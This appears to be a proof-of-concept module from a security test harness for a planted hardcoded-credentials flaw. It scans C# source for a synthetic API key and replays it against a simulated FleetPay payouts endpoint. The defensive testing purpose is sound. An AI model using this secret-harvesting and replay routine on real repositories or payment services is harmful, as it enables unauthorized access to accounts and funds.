"""V-10 Hardcoded Credentials (CWE-798) — synthetic FleetPay key lives in the API source.

The PoC reads the key out of the public repository source (as an attacker would) and uses it
against the simulated fleetpay-sim service. The key value itself is never hardcoded here.
"""

from __future__ import annotations

import re

from common import SYNTHETIC_KEY_PATTERN, http

VULN_ID = "V-10"
TITLE = "Hardcoded Credentials"

PATTERN = re.compile(SYNTHETIC_KEY_PATTERN)


def exploit(ctx):
    sources = sorted(ctx.project_dir.rglob("*.cs"))
    found = []
    for source in sources:
        for match in PATTERN.findall(source.read_text(encoding="utf-8", errors="replace")):
            found.append((source, match))

    if not found:
        return False, f"no synthetic credential literal in {ctx.project_dir.name} source ({len(sources)} files scanned)"

    source, key = found[0]
    resp = http(
        "GET",
        ctx.fleetpay_url.rstrip("/") + "/v1/payouts/summary",
        headers={"X-Api-Key": key},
    )
    if resp.status == 200:
        return True, f"credential extracted from {source.relative_to(ctx.repo_root)} and accepted by fleetpay-sim of the vulnerable zone"
    return False, f"literal found in {source.name} but fleetpay-sim answered HTTP {resp.status}"
